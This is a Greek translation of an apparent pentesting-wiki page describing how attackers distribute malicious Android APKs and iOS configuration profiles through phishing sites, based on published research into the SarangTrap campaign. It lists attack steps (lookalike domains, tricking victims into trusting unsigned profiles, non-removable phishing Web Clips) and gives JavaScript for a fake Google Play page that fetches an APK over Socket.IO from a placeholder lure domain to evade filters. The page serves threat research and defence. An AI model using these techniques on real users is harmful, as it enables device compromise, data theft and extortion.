# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Ηλεκτρονικό ψάρεμα σε κινητά και διανομή κακόβουλων εφαρμογών (Android και iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Αυτή η σελίδα παρουσιάζει τεχνικές που χρησιμοποιούν οι φορείς απειλών για τη διανομή **κακόβουλων APK Android** και **προφίλ διαμόρφωσης για κινητές συσκευές iOS** μέσω ηλεκτρονικού ψαρέματος (SEO, κοινωνική μηχανική, ψεύτικα καταστήματα, εφαρμογές γνωριμιών, κ.λπ.).
> Το υλικό βασίζεται στην καμπάνια SarangTrap, την οποία αποκάλυψε η Zimperium zLabs (2025), καθώς και σε άλλες δημόσιες έρευνες.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Ροή επίθεσης

1. **Υποδομή SEO/ηλεκτρονικού ψαρέματος**
   * Κατοχυρώστε δεκάδες παρόμοιους τομείς (γνωριμίες, κοινή χρήση στο cloud, υπηρεσίες αυτοκινήτων…).  
     – Χρησιμοποιήστε λέξεις-κλειδιά στην τοπική γλώσσα και emoji στο στοιχείο `<title>` για καλύτερη κατάταξη στην Google.  
     – Φιλοξενήστε *τόσο* οδηγίες εγκατάστασης για Android (`.apk`) όσο και για iOS στην ίδια σελίδα προορισμού.
2. **Λήψη πρώτου σταδίου**
   * Android: άμεσος σύνδεσμος προς ένα APK *χωρίς υπογραφή* ή από «κατάστημα τρίτου μέρους».  
   * iOS: `itms-services://` ή απλός σύνδεσμος HTTPS προς ένα κακόβουλο προφίλ **mobileconfig** (βλ. παρακάτω).
3. **Συμπεριφορά Android μετά την εγκατάσταση**
   * Η εκτέλεση που ενεργοποιείται από C2, η κατάχρηση δικαιωμάτων, οι παρακάμψεις προστασίας από dropper, η συλλογή δεδομένων στο παρασκήνιο και άλλες συμπεριφορές κακόβουλου λογισμικού μετά την εγκατάσταση καλύπτονται στην ειδική σελίδα για τη μετα-εκμετάλλευση κακόβουλου λογισμικού Android παρακάτω.
4. **Τεχνική διανομής για iOS**
   * Ένα μόνο **προφίλ διαμόρφωσης για κινητές συσκευές** μπορεί να ζητήσει `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` κ.λπ., ώστε να εγγράψει τη συσκευή σε εποπτεία τύπου «MDM».  
   * Οδηγίες κοινωνικής μηχανικής:
     1. Ανοίξτε τις Ρυθμίσεις ➜ *Έγινε λήψη προφίλ*.
     2. Πατήστε *Εγκατάσταση* τρεις φορές (στιγμιότυπα οθόνης στη σελίδα ηλεκτρονικού ψαρέματος).  
     3. Εμπιστευτείτε το προφίλ χωρίς υπογραφή ➜ ο εισβολέας αποκτά δικαιώματα για *Επαφές* και *Φωτογραφίες* χωρίς έλεγχο από το App Store.
5. **Φορτίο Web Clip για iOS (εικονίδιο εφαρμογής ηλεκτρονικού ψαρέματος)**
   * Τα φορτία `com.apple.webClip.managed` μπορούν να **καρφιτσώσουν μια διεύθυνση URL ηλεκτρονικού ψαρέματος στην Αρχική οθόνη** με επώνυμο εικονίδιο/ετικέτα.
   * Τα Web Clip μπορούν να εκτελούνται σε **πλήρη οθόνη** (κρύβοντας το περιβάλλον εργασίας του προγράμματος περιήγησης) και να επισημαίνονται ως **μη αφαιρούμενα**, αναγκάζοντας το θύμα να διαγράψει το προφίλ για να αφαιρέσει το εικονίδιο.<sup>[[3]](#references)</sup>
6. **Επίπεδο δικτύου**
   * Απλό HTTP, συχνά στη θύρα 80, με κεφαλίδα HOST όπως `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (χωρίς TLS → εντοπίζεται εύκολα).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Κακόβουλο λογισμικό Android: δραστηριότητες μετά την εκμετάλλευση

Για τεχνικές μετά την εγκατάσταση που χρησιμοποιούνται από κακόβουλο λογισμικό Android, όπως C2, κατάχρηση των Υπηρεσιών προσβασιμότητας, επικαλύψεις, αυτοματοποίηση ATS, σταδιακή φόρτωση DEX, premium SMS και μηχανισμοί παραμονής, δείτε:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Παράνομη διανομή APK μέσω Socket.IO/WebSocket + ψεύτικες σελίδες Google Play

Οι επιτιθέμενοι αντικαθιστούν όλο και συχνότερα τους στατικούς συνδέσμους APK με ένα κανάλι Socket.IO/WebSocket ενσωματωμένο σε παραπλανητικές σελίδες που μοιάζουν με το Google Play. Έτσι αποκρύπτεται η διεύθυνση URL του ωφέλιμου φορτίου, παρακάμπτονται τα φίλτρα URL/επέκτασης και διατηρείται μια ρεαλιστική εμπειρία εγκατάστασης.<sup>[[2]](#references)[[4]](#references)</sup>

Τυπική ροή λειτουργίας του προγράμματος-πελάτη που παρατηρήθηκε στην πράξη:

<details>
<summary>Ψεύτικος downloader του Play μέσω Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Γιατί διαφεύγει από τους απλούς μηχανισμούς ελέγχου:
- Δεν εκτίθεται στατική διεύθυνση URL APK· το ωφέλιμο φορτίο ανακατασκευάζεται στη μνήμη από πλαίσια WebSocket.
- Τα φίλτρα URL/MIME/επέκτασης που αποκλείουν άμεσες αποκρίσεις .apk μπορεί να μην εντοπίσουν δυαδικά δεδομένα που διοχετεύονται μέσω WebSockets/Socket.IO.
- Τα προγράμματα ανίχνευσης και τα περιβάλλοντα δοκιμών URL που δεν εκτελούν WebSockets δεν θα ανακτήσουν το ωφέλιμο φορτίο.

Δείτε επίσης τεχνικές και εργαλεία για WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Η σκοτεινή πλευρά του ρομαντισμού: Εκστρατεία εκβιασμού SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Ρυθμίσεις ωφέλιμου φορτίου Web Clips για συσκευές Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Τραπεζικό trojan με στόχο χρήστες Android στην Ινδονησία και το Βιετνάμ](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
